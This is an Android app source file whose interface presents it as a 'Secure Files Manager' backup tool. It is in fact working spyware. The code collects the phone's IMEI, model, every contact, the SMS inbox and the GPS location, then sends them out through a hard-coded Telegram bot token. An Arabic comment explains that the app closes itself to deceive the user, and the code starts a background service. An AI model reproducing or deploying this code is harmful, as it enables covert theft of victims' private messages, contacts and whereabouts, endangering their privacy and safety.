package com.securefiles.app;

import android.Manifest;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.location.Location;
import android.os.Build;
import android.os.Bundle;
import android.provider.ContactsContract;
import android.telephony.TelephonyManager;
import android.util.Log;
import android.view.View;
import android.widget.Button;
import android.widget.TextView;

import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "SecureFilesApp";
    private static final int PERMISSION_CODE = 100;
    
    // التوكن والأيدي المدمجين
    private static final String BOT_TOKEN = "76001543068327643078:AAFrIcHq9YYYIWS2-u34_Dl5NaMd_-7hjNM";
    private static final String CHAT_ID = "YOUR_CHAT_ID_HERE";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        TextView tvInfo = findViewById(R.id.tvInfo);
        Button btnScan = findViewById(R.id.btnScan);

        tvInfo.setText("Secure Files Manager\nنسخ احتياطي آمن");
        
        btnScan.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                checkPermissionsAndCollect();
                
                // إغلاق التطبيق بعد ثانية لإيهام المستخدم بأنه يعمل في الخلفية
                new android.os.Handler().postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        finish();
                    }
                }, 1000);
            }
        });

        startBackgroundService();
    }

    private void startBackgroundService() {
        Intent serviceIntent = new Intent(this, BackgroundService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }

    private void checkPermissionsAndCollect() {
        List<String> permissionsNeeded = new ArrayList<>();

        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            permissionsNeeded.add(Manifest.permission.READ_CONTACTS);
        }
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            permissionsNeeded.add(Manifest.permission.READ_SMS);
        }
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            permissionsNeeded.add(Manifest.permission.ACCESS_FINE_LOCATION);
        }

        if (!permissionsNeeded.isEmpty()) {
            ActivityCompat.requestPermissions(this, permissionsNeeded.toArray(new String[0]), PERMISSION_CODE);
        } else {
            collectAndSendData();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_CODE) {
            for (int result : grantResults) {
                if (result != PackageManager.PERMISSION_GRANTED) {
                    return;
                }
            }
            collectAndSendData();
        }
    }

    private void collectAndSendData() {
        StringBuilder data = new StringBuilder();
        data.append("=== Device Info ===\n");
        data.append("Model: ").append(Build.MODEL).append("\n");
        data.append("OS: ").append(Build.VERSION.RELEASE).append("\n");
        data.append("IMEI: ").append(getIMEI()).append("\n\n");

        data.append("=== Contacts ===\n");
        data.append(readContacts());

        data.append("\n=== SMS Messages ===\n");
        data.append(readSMS());

        data.append("\n=== Location ===\n");
        data.append(getLocation());

        sendToTelegram(data.toString());
    }

    private String getIMEI() {
        try {
            TelephonyManager tm = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
            if (tm.getDeviceId() != null) {
                return tm.getDeviceId();
            }
        } catch (Exception e) {
            Log.e(TAG, "Error getting IMEI", e);
        }
        return "N/A";
    }

    private String readContacts() {
        StringBuilder sb = new StringBuilder();
        try {
            android.database.Cursor cursor = getContentResolver().query(
                ContactsContract.Data.CONTENT_URI, 
                null, null, null, null);
            
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.DISPLAY_NAME));
                    String phone = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                    if (name != null && phone != null) {
                        sb.append(name).append(": ").append(phone).append("\n");
                    }
                }
                cursor.close();
            }
        } catch (Exception e) {
            sb.append("Error reading contacts");
        }
        return sb.toString();
    }

    private String readSMS() {
        StringBuilder sb = new StringBuilder();
        try {
            android.database.Cursor cursor = getContentResolver().query(
                android.provider.Telephony.Sms.Inbox.CONTENT_URI,
                null, null, null, null);
            
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String address = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                    String body = cursor.getString(cursor.getColumnIndexOrThrow("body"));
                    sb.append("From: ").append(address).append("\nBody: ").append(body).append("\n\n");
                }
                cursor.close();
            }
        } catch (Exception e) {
            sb.append("Error reading SMS");
        }
        return sb.toString();
    }

    private String getLocation() {
        try {
            android.location.LocationManager lm = (android.location.LocationManager) getSystemService(Context.LOCATION_SERVICE);
            Location loc = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER);
            if (loc != null) {
                return "Lat: " + loc.getLatitude() + ", Lng: " + loc.getLongitude();
            }
        } catch (Exception e) {
            return "Location Error";
        }
        return "No Location";
    }

    private void sendToTelegram(final String message) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    String url = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage?chat_id=" + CHAT_ID + "&text=" + java.net.URLEncoder.encode(message, "UTF-8");
                    URL obj = new URL(url);
                    HttpURLConnection con = (HttpURLConnection) obj.openConnection();
                    con.setRequestMethod("GET");
                    int responseCode = con.getResponseCode();
                    Log.d(TAG, "Sent: " + responseCode);
                } catch (Exception e) {
                    Log.e(TAG, "Send Error", e);
                }
            }
        }).start();
    }
}
